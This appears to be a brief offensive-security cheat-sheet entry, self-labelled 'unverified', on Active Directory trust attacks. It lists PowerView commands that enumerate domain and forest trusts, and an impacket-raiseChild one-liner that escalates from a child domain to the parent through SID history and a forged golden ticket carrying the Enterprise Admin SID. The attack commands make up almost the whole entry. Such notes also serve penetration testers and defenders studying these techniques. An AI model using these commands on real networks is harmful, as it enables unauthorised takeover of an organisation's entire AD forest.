---
title: Trusts
description: Enumerate domain and forest trusts and escalate from a child domain to its parent (cross-domain & forest).
status: unverified
origin: privilege-escalation/active-directory-privesc.md §14
related:
  - active-directory/domain-persistence
---

```bash
PS> Get-DomainTrust; Get-ForestTrust
# Child→parent via SID history (inter-realm golden ticket with Enterprise Admin SID)
impacket-raiseChild DOMAIN/USER:PASS      # automates child→parent
```
